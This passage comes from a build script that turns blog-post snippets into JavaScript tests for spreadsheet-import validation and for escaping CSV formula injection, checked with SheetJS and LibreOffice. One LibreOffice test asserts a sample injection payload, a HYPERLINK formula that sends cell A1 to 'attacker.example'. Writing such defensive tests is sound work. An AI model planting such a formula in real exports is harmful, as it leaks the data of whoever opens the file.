  assert.strictEqual(new Date(Date.UTC(1, 0, 1)).getUTCFullYear(), 1901); // why isDate uses setUTCFullYear
  for (const y of ["0001-01-01", "0099-12-31", "0004-02-29", "9999-12-31"]) assert.deepStrictEqual(isDate(y), { value: y }, y);
  assert.deepStrictEqual(isDate("0001-02-29"), { error: "is not a real date" });
  for (const bad of ["2026-02-29", "2026-02-31", "2026-13-01", "2026-00-10", "2026-04-31"]) assert.deepStrictEqual(isDate(bad), { error: "is not a real date" }, bad);
  for (const bad of ["31/03/2026", "2026-1-01", "2026-01-05 10:00", "2026-01-05T13:30:00", "20260105", "5 Jan 2026", "46027"]) assert.deepStrictEqual(isDate(bad), { error: "is not a date in the form YYYY-MM-DD" }, bad);
  const seats = isWholeNumber(1, 10000);
  assert.deepStrictEqual(seats("3"), { value: 3 });
  assert.deepStrictEqual(seats("10000"), { value: 10000 });
  assert.deepStrictEqual(seats("1"), { value: 1 });
  assert.deepStrictEqual(seats("0"), { error: "must be between 1 and 10,000" });
  assert.deepStrictEqual(seats("-3"), { error: "must be between 1 and 10,000" });
  assert.deepStrictEqual(seats("10001"), { error: "must be between 1 and 10,000" });
  assert.deepStrictEqual(seats("99999999999999999999"), { error: "is too large" });
  assert.deepStrictEqual(isWholeNumber(-Infinity, Infinity)("9007199254740991"), { value: 9007199254740991 });
  assert.deepStrictEqual(isWholeNumber(-Infinity, Infinity)("9007199254740993"), { error: "is too large" });
  assert.deepStrictEqual(isWholeNumber(-Infinity, Infinity)("-99999999999999999999"), { error: "is too small" });
  for (const bad of ["1.5", "1,000", "1e3", "three", "3 seats", "+3", String(0.1 * 3 * 10 - 1)]) assert.deepStrictEqual(seats(bad), { error: "is not a whole number" }, bad);
});
ok("err: columnLetter", () => {
  assert.deepStrictEqual([0, 25, 26, 27, 51, 52, 701, 702, 16383].map(columnLetter), ["A", "Z", "AA", "AB", "AZ", "BA", "ZZ", "AAA", "XFD"]);
});
ok("err: the example gives the lines shown in the post", () => {
  const { result, lines } = errExample();
  assert.deepStrictEqual(lines, ERR_LINES);
  assert.deepStrictEqual(result.fileErrors, []);
  assert.deepStrictEqual(result.errors.map((e) => e.cell), ["B3", "C3", "A4", "D4", "B5", "C5", "D5", "C8", "D8"]);
  assert.deepStrictEqual(result.badRows, [3, 4, 5, 8]);
  assert.deepStrictEqual(result.valid, [
    { rowNumber: 2, data: { name: "Yui Tanaka", email: "yui@example.jp", signupDate: "2026-01-05", seats: 3 } },
    { rowNumber: 7, data: { name: "Lee Chen", email: "lee@example.com", signupDate: null, seats: null } },
  ]);
  // The grid snippet gives what its comments say.
  const cellsFn = new Function("result", %%ERR_CELLS_JSON%%.replace(/\nmessagesByCell\.get[^\n]*\nmessagesByCell\.has[^\n]*$/, "") + "\nreturn messagesByCell;");
  const byCell = cellsFn(result);
  assert.deepStrictEqual(byCell.get("B5"), ["Email is a duplicate (first seen in B4)"]);
  assert.strictEqual(byCell.has("A2"), false);
  assert(%%ERR_CELLS_JSON%%.includes(`messagesByCell.get("B5"); // ['Email is a duplicate (first seen in B4)']`));
  assert.strictEqual(byCell.size, 9);
  const twoMsgs = cellsFn({ errors: [{ cell: "C3", label: "End", message: "is before Start" }, { cell: "C3", label: "End", message: "is in the future" }] });
  assert.deepStrictEqual(twoMsgs.get("C3"), ["End is before Start", "End is in the future"]);
  assert.deepStrictEqual(result.errors[4], { cell: "B5", rowNumber: 5, columnIndex: 1, label: "Email", value: "Ana@Example.com", message: "is a duplicate", note: "first seen in B4" });
  assert.deepStrictEqual(result.errors[0], { cell: "B3", rowNumber: 3, columnIndex: 1, label: "Email", value: "ken@example", message: "is not an email address", note: undefined });
  assert.strictEqual(result.moreErrors, 0);
});
ok("err: addresses follow the sheet, not the array", () => {
  const { rows, columns } = errExample();
  // The same table stored from B3: rows[0][0] is cell B3.
  const r = validateRows(rows, 0, columns, FIELDS, { origin: { row: 2, col: 1 } });
  assert.deepStrictEqual(r.errors.slice(0, 3).map((e) => e.cell), ["C5", "D5", "B6"]);
  assert.deepStrictEqual(r.valid.map((v) => v.rowNumber), [4, 9]);
  assert.deepStrictEqual(summarizeErrors(r.errors)[0], 'Email is not an email address: C5 ("ken@example")');
  // A title and a blank line above the header: header index 2, data from row 4.
  const titled = [["Customer export"], [], ...rows.slice(0, 3)];
  assert.deepStrictEqual(validateRows(titled, 2, columns, FIELDS).errors.map((e) => e.cell), ["B5", "C5"]);
  // Columns in another order, with an unmapped column in between that is never checked.
  const moved = [["Seats", "Notes", "Email", "Name"], ["0", "<b>vip</b>", "x", "Yui"]];
  const m = validateRows(moved, 0, { seats: 0, email: 2, name: 3 }, FIELDS);
  assert.deepStrictEqual(m.errors.map((e) => e.cell), ["C2", "A2"]);
  // A row is blank when its mapped columns are empty, even if another column has text.
  const notes = [["Name", "Email", "Notes"], ["", "", "call back"], ["Yui", "yui@example.jp", ""]];
  const n = validateRows(notes, 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual([n.errors, n.valid.map((v) => v.rowNumber)], [[], [3]]);
});
ok("err: file-level errors stop row checks", () => {
  const { rows } = errExample();
  const r = validateRows(rows, 0, { name: 0, seats: 3 }, FIELDS);
  assert.deepStrictEqual(r.fileErrors, ['No column for the required field "Email".']);
  assert.deepStrictEqual([r.errors.length, r.valid.length, r.badRows.length], [0, 0, 0]);
  const none = validateRows(rows, 0, {}, FIELDS);
  assert.deepStrictEqual(none.fileErrors, ['No column for the required field "Name".', 'No column for the required field "Email".']);
  const empty = validateRows([rows[0], [], ["", " ", null]], 0, { name: 0, email: 1, signupDate: 2, seats: 3 }, FIELDS);
  assert.deepStrictEqual(empty.fileErrors, ["The file has no data rows."]);
  assert.deepStrictEqual(validateRows([rows[0]], 0, { name: 0, email: 1 }, FIELDS).fileErrors, ["The file has no data rows."]);
  assert.deepStrictEqual(validateRows([], 0, { name: 0, email: 1 }, FIELDS).fileErrors, ["The file has no data rows."]);
  // Optional fields may be left unmapped: they are not in data at all.
  const r2 = validateRows([["Name", "Email"], ["Yui", "yui@example.jp"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(r2.valid, [{ rowNumber: 2, data: { name: "Yui", email: "yui@example.jp" } }]);
  // The imported email keeps its case; only the duplicate check ignores it.
  const kept = validateRows([["Name", "Email"], ["Yui", "Yui@Example.jp"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.strictEqual(kept.valid[0].data.email, "Yui@Example.jp");
});
ok("err: spaces, numbers, short rows and missing cells", () => {
  const head = ["Name", "Email", "Signup date", "Seats"];
  const cols = { name: 0, email: 1, signupDate: 2, seats: 3 };
  const r = validateRows([head,
    ["  Yui  ", "\u00a0yui@example.jp ", "2026-01-05", 3],
    ["Ken", "ken@example.com", 46027, 2.5],
    ["", "", "", "4"],
    [null, undefined],
    ["Bo"],
    ["Ana", "ana@example.com", "2026-03-01", 1e21]], 0, cols, FIELDS);
  assert.deepStrictEqual(r.valid, [{ rowNumber: 2, data: { name: "Yui", email: "yui@example.jp", signupDate: "2026-01-05", seats: 3 } }]);
  assert.deepStrictEqual(r.errors.map((e) => `${e.cell} ${e.message}`), [
    "C3 is not a date in the form YYYY-MM-DD", "D3 is not a whole number",
    "A4 is empty", "B4 is empty", "B6 is empty", "D7 is not a whole number"]);
  assert.strictEqual(r.errors[0].value, "46027"); // an Excel date serial number, as text
  // Floats, very large numbers and Date objects become text that the checks reject.
  const odd = validateRows([head, ["Al", "al@x.io", new Date(Date.UTC(2026, 0, 5)), 0.1 + 0.2], ["Bo", "bo@x.io", "", 1e21]], 0, cols, FIELDS);
  assert.deepStrictEqual(odd.errors.map((e) => `${e.cell} ${e.message}`), ["C2 is not a date in the form YYYY-MM-DD", "D2 is not a whole number", "D3 is not a whole number"]);
  assert.deepStrictEqual([odd.errors[1].value, odd.errors[2].value], ["0.30000000000000004", "1e+21"]);
  assert.deepStrictEqual(r.badRows, [3, 4, 6, 7]); // row 5 is blank
});
ok("err: duplicates, and the error limit", () => {
  const rows = [["Name", "Email"], ...Array.from({ length: 6 }, (_, i) => [`P${i}`, i % 2 ? "Same@example.com" : "same@example.com"])];
  const r = validateRows(rows, 0, { name: 0, email: 1 }, FIELDS, { maxErrors: 3 });
  assert.deepStrictEqual(r.errors.map((e) => `${e.cell} ${e.message} ${e.note}`), ["B3 is a duplicate first seen in B2", "B4 is a duplicate first seen in B2", "B5 is a duplicate first seen in B2"]);
  assert.strictEqual(r.moreErrors, 2);
  assert.deepStrictEqual(r.badRows, [3, 4, 5, 6, 7]); // rows past the limit are still bad
  assert.deepStrictEqual(summarizeErrors(r.errors), ['Email is a duplicate: B3:B5 (3 cells; B3 is "Same@example.com", first seen in B2)']);
  // The first occurrence counts even if its row has another error.
  const firstBad = validateRows([["Name", "Email"], ["", "a@x.io"], ["B", "a@x.io"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(firstBad.errors.map((e) => `${e.cell} ${e.message}`), ["A2 is empty", "B3 is a duplicate"]);
  assert.deepStrictEqual(firstBad.valid, []);
  // A zero-width space at the start survives trim(), so the duplicate is missed.
  // A blank row between two bad rows splits the range.
  const gap = validateRows([["Name", "Email"], ["A", "x"], [], ["B", "y"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(summarizeErrors(gap.errors), ['Email is not an email address: B2, B4 (2 cells; B2 is "x")']);
  const zw = validateRows([["Name", "Email"], ["A", "ken@example.com"], ["B", "\u200bken@example.com"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual([zw.errors.length, zw.valid.length], [0, 2]);
  // An invalid value is not remembered as seen.
  const invalid = validateRows([["Name", "Email"], ["A", "bad"], ["B", "bad"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(invalid.errors.map((e) => e.message), ["is not an email address", "is not an email address"]);
  // The limit line in the example: one and several.
  const many = [["Name", "Email"], ...Array.from({ length: 1003 }, (_, i) => [`P${i}`, "x"])];
  const big = validateRows(many, 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual([big.errors.length, big.moreErrors], [1000, 3]);
  assert.deepStrictEqual(summarizeErrors(big.errors), ['Email is not an email address: B2:B1001 (1000 cells; B2 is "x")']);
  const src = %%ERR_USE_JSON%%;
  const limitLine = (n) => new Function("n", "return `${n} more ${n === 1 ? \"problem was\" : \"problems were\"} found but not listed.`;")(n);
  assert(src.includes('${n} more ${n === 1 ? "problem was" : "problems were"} found but not listed.'));
  assert.deepStrictEqual([limitLine(1), limitLine(3)], ["1 more problem was found but not listed.", "3 more problems were found but not listed."]);
});
ok("err: summary ranges, limits and quoting", () => {
  assert.deepStrictEqual(rowRanges([14, 15, 16, 20, 22, 23]), [{ from: 14, to: 16 }, { from: 20, to: 20 }, { from: 22, to: 23 }]);
  assert.deepStrictEqual(rowRanges([2, 2, 3]), [{ from: 2, to: 3 }]);
  const many = [2, 3, 5, 7, 9, 11, 12].map((row) => ({ cell: "AB" + row, columnIndex: 27, rowNumber: row, label: "Seats", value: "x", message: "is not a whole number" }));
  assert.deepStrictEqual(summarizeErrors(many), ['Seats is not a whole number: AB2:AB3, AB5, AB7, AB9 and 2 more cells (7 cells; AB2 is "x")']);
  assert.deepStrictEqual(summarizeErrors(many, { maxRanges: 10 }), ['Seats is not a whole number: AB2:AB3, AB5, AB7, AB9, AB11:AB12 (7 cells; AB2 is "x")']);
  assert.deepStrictEqual(summarizeErrors([]), []);
  assert.strictEqual(quoteValue('say "hi"\nnow'), '"say \\"hi\\"\\nnow"');
  assert.strictEqual(quoteValue("x".repeat(40)), JSON.stringify("x".repeat(40)));
  assert.strictEqual(quoteValue("x".repeat(45)), JSON.stringify("x".repeat(39) + "\u2026"));
  assert.strictEqual(quoteValue("\u{1F600}".repeat(41)), JSON.stringify("\u{1F600}".repeat(39) + "\u2026"));
  const family = "\u{1F468}\u200d\u{1F469}\u200d\u{1F467}";
  assert.strictEqual(quoteValue("x".repeat(38) + family + "yz"), JSON.stringify("x".repeat(38) + family + "\u2026"));
  // Errors added out of order are sorted first.
  const late = [9, 3, 4].map((row) => ({ cell: "C" + row, columnIndex: 2, rowNumber: row, label: "End", value: String(row), message: "is before Start" }));
  assert.deepStrictEqual(summarizeErrors(late), ['End is before Start: C3:C4, C9 (3 cells; C3 is "3")']);
  // The same cell reported twice with the same message counts once.
  const twice = [3, 3, 4].map((row) => ({ cell: "C" + row, columnIndex: 2, rowNumber: row, label: "End", value: "x", message: "is before Start" }));
  assert.deepStrictEqual(summarizeErrors(twice), ['End is before Start: C3:C4 (2 cells; C3 is "x")']);
  assert.deepStrictEqual(summarizeErrors(twice.slice(0, 2)), ['End is before Start: C3 ("x")']);
  // ...but with another message it gets its own line.
  const other = [{ cell: "C3", columnIndex: 2, rowNumber: 3, label: "End", value: "x", message: "is before Start" }, { cell: "C3", columnIndex: 2, rowNumber: 3, label: "End", value: "x", message: "is in the future" }];
  assert.strictEqual(summarizeErrors(other).length, 2);
  // Duplicates of different first cells share one line; only the example's note is shown.
  const dups = [["Name", "Email"], ["A", "a@x.io"], ["B", "b@x.io"], ["C", "a@x.io"], ["D", "b@x.io"]];
  const dupErrors = validateRows(dups, 0, { name: 0, email: 1 }, FIELDS).errors;
  assert.deepStrictEqual(dupErrors.map((e) => e.note), ["first seen in B2", "first seen in B3"]);
  assert.deepStrictEqual(summarizeErrors(dupErrors), ['Email is a duplicate: B4:B5 (2 cells; B4 is "a@x.io", first seen in B2)']);
  // Same problem in two columns: two lines, ordered by first row, then by column. Empty cells have no example.
  const two = [
    { cell: "D2", columnIndex: 3, rowNumber: 2, label: "Seats", value: "", message: "is empty" },
    { cell: "A2", columnIndex: 0, rowNumber: 2, label: "Name", value: "", message: "is empty" },
    { cell: "A9", columnIndex: 0, rowNumber: 9, label: "Name", value: "", message: "is empty" },
  ];
  assert.deepStrictEqual(summarizeErrors(two), ["Name is empty: A2, A9 (2 cells)", "Seats is empty: D2"]);
});
ok("err: leading zeros and range messages", () => {
  assert.deepStrictEqual(isWholeNumber(1, 10000)("007"), { value: 7 });
  assert.deepStrictEqual(isWholeNumber(1, 10000)("1,000"), { error: "is not a whole number" });
  assert.deepStrictEqual(isWholeNumber(1, Infinity)("0"), { error: "must be between 1 and \u221e" });
});
ok("err: SheetJS rows and origin keep sheet addresses, blank rows included", () => {
  const { rows: exampleRows, columns } = errExample();
  // The example table placed at B3 in a saved .xlsx; its blank row (sheet row 8) has no cells at all.
  const roundTrip = (ws) => {
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "S");
    const back = XLSX.read(XLSX.write(wb, { type: "buffer", bookType: "xlsx" }), { type: "buffer" });
    return back.Sheets.S;
  };
  const built = XLSX.utils.aoa_to_sheet(exampleRows.slice(0, 5), { origin: "B3" });
  XLSX.utils.sheet_add_aoa(built, exampleRows.slice(6), { origin: "B9" });
  built["!ref"] = "B3:E10"; // as Excel saves it: the used range, not from A1
  const sheet = roundTrip(built);
  const run = new Function("XLSX", "sheet", "columns", "FIELDS", "validateRows", %%ERR_SHEETJS_JSON%% + "\nreturn { rows, origin, result };");
  const { rows, origin, result } = run(XLSX, sheet, columns, FIELDS, validateRows);
  assert.deepStrictEqual(origin, { row: 2, col: 1 });
  assert.strictEqual(rows.length, exampleRows.length);
  assert.deepStrictEqual(result.errors.slice(0, 3).map((e) => e.cell), ["C5", "D5", "B6"]);
  assert.deepStrictEqual(result.valid.map((v) => v.rowNumber), [4, 9]);
  // A sheet with an empty row 3: blankrows: true keeps it, blankrows: false makes the addresses drift.
  const gapBuilt = XLSX.utils.aoa_to_sheet([["Name", "Email"], ["A", "x"]]);
  XLSX.utils.sheet_add_aoa(gapBuilt, [["B", "y"]], { origin: "A4" });
  const gap = roundTrip(gapBuilt);
  const g = run(XLSX, gap, { name: 0, email: 1 }, FIELDS, validateRows);
  assert.deepStrictEqual(g.result.errors.map((e) => e.cell), ["B2", "B4"]);
  const dropped = XLSX.utils.sheet_to_json(gap, { header: 1, blankrows: false });
  assert.deepStrictEqual(validateRows(dropped, 0, { name: 0, email: 1 }, FIELDS).errors.map((e) => e.cell), ["B2", "B3"]); // drifted
});
ok("err: quoteValue falls back to code points without Intl.Segmenter", () => {
  const src = %%ERR_SUMMARY_JSON%%;
  const fallback = new Function("Intl", "columnLetter", src + "\nreturn quoteValue;")({}, columnLetter);
  assert.strictEqual(fallback("x".repeat(45)), JSON.stringify("x".repeat(39) + "\u2026"));
  assert.strictEqual(fallback("\u{1F600}".repeat(41)), JSON.stringify("\u{1F600}".repeat(39) + "\u2026"));
  assert.strictEqual(fallback("short"), '"short"');
});
ok("err: snippets have no invisible characters", () => {
  for (const s of %%ERR_ALL_JSON%%) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
});
}
"""
for _k in ["ERR_CHECKS", "ERR_VALIDATE", "ERR_SUMMARY", "ERR_USE"]:
    ERR_TESTS = ERR_TESTS.replace("%%" + _k + "%%", globals()[_k])
for _k in _err_names:
    ERR_TESTS = ERR_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
ERR_TESTS = ERR_TESTS.replace("%%ERR_ALL_JSON%%", _json.dumps([globals()[k] for k in _err_names]))
out += ERR_TESTS

# --- blog/escape-csv-formula-injection-javascript ---
import html as _html
_fi_names = ["FI_PROBLEM", "FI_ESCAPE", "FI_CSV", "FI_EXAMPLE", "FI_UNESCAPE", "FI_SHEETJS", "FI_AMOUNT", "FI_LO_CMD", "FI_PAYLOAD", "FI_DOWNLOAD"]
_fi_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/escape-csv-formula-injection-javascript.html")).read()
_fi_table = []
for _v, _f, _row in _re.findall(r"<tr class=\"fi\" data-value='([^']*)' data-field='([^']*)'>(.*?)</tr>", _fi_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    _fi_table.append([_html.unescape(_v), _html.unescape(_f), _cells[0], _cells[1]])
assert len(_fi_table) == 15, len(_fi_table)
FI_TESTS = r"""
// --- blog/escape-csv-formula-injection-javascript ---
{
%%FI_ESCAPE%%
%%FI_CSV%%
%%FI_UNESCAPE%%
const fiSrc = %%FI_ESCAPE_JSON%% + "\n" + %%FI_CSV_JSON%% + "\n" + %%FI_UNESCAPE_JSON%%;
const fiX = require(process.env.XLSX_MODULE || "xlsx");
const fiRead = (csv) => { const wb = fiX.read(csv, { type: "string" }); return wb.Sheets[wb.SheetNames[0]]; };
const fiStrings = ["", "'", "''", "'hi", "''=x", "=1+2", "+1", "-", "-5", "@", "@SUM(A1)", "\t", "\t=1", "\r=1+2", "\n=1", " =1+2",
  "O'Brien", "Ana, =1+2", 'Say "hi"', "a\nb", "＝1+2", "plain", "'=1+2", "=", "x'"];

ok("fi: the problem lines give what the comments say", () => {
  const csv = new Function(%%FI_PROBLEM_JSON%% + "\nreturn csv;")();
  const want = %%FI_PROBLEM_JSON%%.split("\n").filter((l) => /^\/\/ (Name|Ana)/.test(l)).map((l) => l.slice(3));
  assert.strictEqual(csv, want.join("\r\n"));
  assert.strictEqual(fiRead(csv).B2.f, "1+2");
});
ok("fi: SheetJS snippet gives what the comments say", () => {
  const src = %%FI_SHEETJS_JSON%%.replace('import * as XLSX from "xlsx";\n', "");
  const body = src.replace(/\nsheet\.A2\.f;.*\nsheet\.A3\.f;.*\nsheet\.A4; .*\n?$/, "\nreturn sheet;");
  assert.notStrictEqual(body, src);
  const sheet = new Function("XLSX", body)(fiX);
  console.log("  (SheetJS " + fiX.version + ") " + JSON.stringify([sheet.A2, sheet.A3, sheet.A4]));
  assert.strictEqual(sheet.A2.f, "1+2");
  assert.strictEqual(sheet.A3.f, "1+2");
  assert.strictEqual(sheet.A4.t, "s"); assert.strictEqual(sheet.A4.v, "'=1+2"); assert.strictEqual(sheet.A4.f, undefined);
  // The Limits section: 0.18.5 keeps no value, so sheet_to_json gives an empty cell; 0.20.3 keeps the text.
  const rows = fiX.utils.sheet_to_json(sheet, { header: 1, defval: null });
  if (fiX.version === "0.18.5") {
    for (const c of [sheet.A2, sheet.A3]) assert.strictEqual(c.v, undefined);
    assert.deepStrictEqual(rows.slice(1, 3), [[null], [null]]);
  } else {
    assert.strictEqual(fiX.version, "0.20.3");
    for (const c of [sheet.A2, sheet.A3]) { assert.strictEqual(c.t, "s"); assert.strictEqual(c.v, "=1+2"); }
    assert.deepStrictEqual(rows.slice(1, 3), [["=1+2"], ["=1+2"]]);
  }
});
ok("fi: escapeFormula and unescapeFormula", () => {
  for (const t of fiStrings) {
    assert.strictEqual(unescapeFormula(escapeFormula(t)), t, JSON.stringify(t));
    const e = escapeFormula(t);
    assert(!/^[=+\-@\t\r]/.test(e), JSON.stringify(t));
    assert.strictEqual(e === t, !/^[=+\-@\t\r']/.test(t), JSON.stringify(t));
  }
  // Random strings over the risky characters round-trip too.
  const chars = ["=", "+", "-", "@", "\t", "\r", "'", "a", " ", '"', ","];
  let seed = 7;
  for (let i = 0; i < 5000; i++) {
    let t = "";
    const len = i % 6;
    for (let j = 0; j < len; j++) { seed = (seed * 1103515245 + 12345) % 2147483648; t += chars[seed % chars.length]; }
    assert.strictEqual(unescapeFormula(escapeFormula(t)), t, JSON.stringify(t));
  }
  // unescapeFormula leaves text alone that escapeFormula would not have written.
  for (const t of ["'hi", "'", "O'Brien", "plain"]) assert.strictEqual(unescapeFormula(t), t);
});
ok("fi: a stricter FORMULA_START still round-trips", () => {
  const src = fiSrc.replace("const FORMULA_START = /^[=+\\-@\\t\\r]/;", "const FORMULA_START = /^[=+\\-@\\t\\r\\n \\u00a0\\uff1d]/;");
  assert.notStrictEqual(src, fiSrc);
  const [esc, unesc] = new Function(src + "\nreturn [escapeFormula, unescapeFormula];")();
  for (const t of [...fiStrings, "\n=1", " =1", "\u00a0=1", "\uff1d1", "' =1"]) assert.strictEqual(unesc(esc(t)), t, JSON.stringify(t));
  assert.strictEqual(esc(" =1"), "' =1");
});
ok("fi: table rows give what the post says", () => {
  const rows = %%FI_TABLE_JSON%%;
  for (const [rawValue, rawField, shownValue, shownField] of rows) {
    const value = rawValue === "NaN" ? NaN : JSON.parse(rawValue);
    const field = JSON.parse(rawField);
    const show = (s) => s.replace(/\t/g, "\\t").replace(/\r/g, "\\r");
    if (field === "TypeError") {
      assert.throws(() => csvField(value), TypeError, rawValue);
      assert.strictEqual(shownField, "throws TypeError");
    } else {
      assert.strictEqual(csvField(value), field, rawValue);
      assert.strictEqual(shownField, show(field), rawValue);
    }
    if (typeof value === "string") assert(shownValue.startsWith(show(JSON.stringify(value))) || shownValue === "'" + value + "'", shownValue);
    else assert(shownValue.startsWith(String(value)), shownValue);
  }
});
ok("fi: example prints what the comments say", () => {
  const src = %%FI_EXAMPLE_JSON%%;
  const lines = [];
  new Function("toCsv", "console", src)(toCsv, { log: (...a) => lines.push(a.join(" ")) });
  const want = src.split("\n").filter((l) => l.startsWith('// "')).map((l) => l.slice(3));
  assert.strictEqual(want.length, 4);
  assert.strictEqual(lines.length, 1);
  assert.strictEqual(lines[0], want.join("\r\n") + "\r\n");
});
ok("fi: asNumber gives what the comments say", () => {
  const src = %%FI_AMOUNT_JSON%%;
  const asNumber = new Function(src.split("\n\n")[0] + "\nreturn asNumber;")();
  const lines = src.split("\n").filter((l) => l.startsWith("asNumber("));
  assert.strictEqual(lines.length, 4);
  for (const l of lines) {
    const [, arg, want] = l.match(/^asNumber\(("[^"]*")\);\s+\/\/ (\S+)/);
    assert.deepStrictEqual(asNumber(JSON.parse(arg)), JSON.parse(want), l);
  }
  for (const t of ["0", "-0", "1e21", "007", " 5", "5 ", "", "0x10", "Infinity", "NaN", "-5"]) {
    const v = asNumber(t);
    if (typeof v === "number") assert.strictEqual(String(v), t);
    else assert.strictEqual(v, t);
  }
  assert.strictEqual(asNumber("-5"), -5);
  for (const t of ["Infinity", "-Infinity", "NaN", "1e999"]) { assert.strictEqual(asNumber(t), t); assert.strictEqual(csvField(asNumber(t)), csvField(t)); }
  assert.strictEqual(asNumber("007"), "007");
  assert.strictEqual(asNumber(""), "");
});
ok("fi: SheetJS converts strings that look like numbers unless raw: true", () => {
  const sheet = fiRead(toCsv([["0012", "TRUE"]]));
  const def = fiX.utils.sheet_to_json(sheet, { header: 1 })[0];
  assert.strictEqual(def[0], 12);
  assert.strictEqual(def[1], true);
  const wb = fiX.read(toCsv([["0012", "TRUE"]]), { type: "string", raw: true });
  assert.deepStrictEqual(fiX.utils.sheet_to_json(wb.Sheets[wb.SheetNames[0]], { header: 1 })[0], ["0012", "TRUE"]);
  // A CRLF inside a field: SheetJS 0.18.5 gives LF, 0.20.3 keeps CRLF.
  assert.strictEqual(fiRead(toCsv([["a\r\nb"]])).A1.v, fiX.version === "0.18.5" ? "a\nb" : "a\r\nb");
});
ok("fi: csvField rejects what it cannot write", () => {
  assert.throws(() => csvField(Object.create(null)), /type object/);
  for (const sep of ['"', "'", "\r", "\n", ",,", "", " ", ":", "=", "\u00a0", 0, null]) assert.throws(() => toCsv([["a"]], sep), RangeError);
  for (const sep of [",", ";", "\t", "|"]) assert.strictEqual(toCsv([["a", "b"]], sep), '"a"' + sep + '"b"\r\n');
  for (const v of [true, false, NaN, Infinity, -Infinity, {}, [], new Date(0), 1n, () => 1]) assert.throws(() => csvField(v), TypeError);
  assert.throws(() => toCsv([["ok", true]]), TypeError);
  assert.strictEqual(csvField(undefined), '""');
  assert.strictEqual(csvField(-0), '"0"');
  // The text of a finite number has only digits, "-", "+", "." and "e".
  for (const n of [0, -5, 12.5, 1e21, -1e-7, 5e-324, Number.MAX_VALUE, -Number.MAX_VALUE, 0.1 + 0.2, -123456789.123]) assert.match(String(n), /^[0-9.e+-]+$/);
  let seed = 3;
  for (let i = 0; i < 2000; i++) { seed = (seed * 1103515245 + 12345) % 2147483648; const n = (seed / 2147483648 - 0.5) * 10 ** ((seed % 600) - 300); assert.match(String(n), /^[0-9.e+-]+$/); }
  assert.strictEqual(csvField(1e21), '"1e+21"');
  assert.strictEqual(csvField(-1e-7), '"-1e-7"');
  assert.strictEqual(toCsv([]), "");
  assert.strictEqual(toCsv([[]]), "\r\n");
});
ok("fi: SheetJS reads toCsv output back as the same cells, never as formulas", () => {
  const values = [...fiStrings, -5, 0, 12.5, -1e-7, 1e21, null];
  const rows = [];
  for (let i = 0; i < values.length; i += 4) rows.push(values.slice(i, i + 4));
  for (const sep of [",", ";", "\t", "|"]) {
    const wb = fiX.read(toCsv(rows, sep), { type: "string", FS: sep });
    const sheet = wb.Sheets[wb.SheetNames[0]];
    for (const [addr, cell] of Object.entries(sheet)) if (addr[0] !== "!") assert.strictEqual(cell.f, undefined, sep + " " + addr);
    const back = fiX.utils.sheet_to_json(sheet, { header: 1, defval: null, raw: true, blankrows: true });
    rows.forEach((row, r) => row.forEach((v, c) => {
      const got = back[r][c];
      if (typeof v === "number") assert.strictEqual(got, v, sep + " " + v);
      else if (v === null || v === "") assert(got === null || got === "", sep + " " + JSON.stringify(v) + " " + JSON.stringify(got));
      else assert.strictEqual(unescapeFormula(String(got)), v, sep + " " + JSON.stringify(v) + " -> " + JSON.stringify(got));
    }));
  }
});
ok("fi: LibreOffice Calc reads the CSV as the post says", () => {
  const { execFileSync } = require("child_process");
  const fs = require("fs"), os = require("os"), path = require("path");
  let version;
  try { version = execFileSync("soffice", ["--version"], { encoding: "utf8" }).trim(); }
  catch (e) { if (process.env.CI) throw e; console.log("SKIP fi libreoffice (no soffice)"); return; }
  console.log("  (" + version + ")");
  const cmd = %%FI_LO_CMD_JSON%%.split("\n").find((l) => l.startsWith("soffice "));
  const filter = cmd.match(/--infilter="([^"]+)"/)[1];
  assert.strictEqual(cmd, 'soffice --headless --infilter="' + filter + '" --convert-to xlsx export.csv');
  const convert = (csv, infilter) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "fi-lo-"));
    fs.writeFileSync(path.join(dir, "export.csv"), csv);
    execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", "--infilter=" + infilter,
      "--convert-to", "xlsx", "--outdir", dir, path.join(dir, "export.csv")], { stdio: "ignore", timeout: 120000 });
    const wb = fiX.read(fs.readFileSync(path.join(dir, "export.xlsx")));
    fs.rmSync(dir, { recursive: true, force: true });
    return wb.Sheets[wb.SheetNames[0]];
  };
  const note = new Function(%%FI_PAYLOAD_JSON%% + "\nreturn note;")();
  const risky = ["=1+2", "+1+2", "-1+2", "@SUM(1)", "\t=1+2", "'hello", "-5", note];
  // Column A: written naively but quoted; column B: written by toCsv; last row: naive and unquoted.
  const csv = risky.map((t) => '"' + t.replaceAll('"', '""') + '",' + csvField(t)).join("\r\n") + "\r\n=1+2,\r\n";
  const cell = (s, a) => ({ t: s[a].t, v: s[a].v, f: s[a].f });
  const plain = convert(csv, filter);
  // Evaluate formulas on: a quoted "=1+2" is still a formula showing 3; so is an unquoted one.
  assert.deepStrictEqual(cell(plain, "A1"), { t: "n", v: 3, f: "1+2" });
  assert.deepStrictEqual(cell(plain, "A" + (risky.length + 1)), { t: "n", v: 3, f: "1+2" });
  // In this version only "=" started a formula: + - @ and tab stayed text, "-5" became a number.
  for (let i = 1; i < 7; i++) assert.strictEqual(plain["A" + (i + 1)].f, undefined, risky[i]);
  // The payload: a formula that reads A1 and builds a link from it.
  assert.match(plain.A8.f, /^HYPERLINK\("https:\/\/attacker\.example\/\?d="&A1,"Details"\)$/);
  console.log("  payload cell: " + JSON.stringify(cell(plain, "A8")));
  assert.deepStrictEqual(cell(plain, "A7"), { t: "n", v: -5, f: undefined });
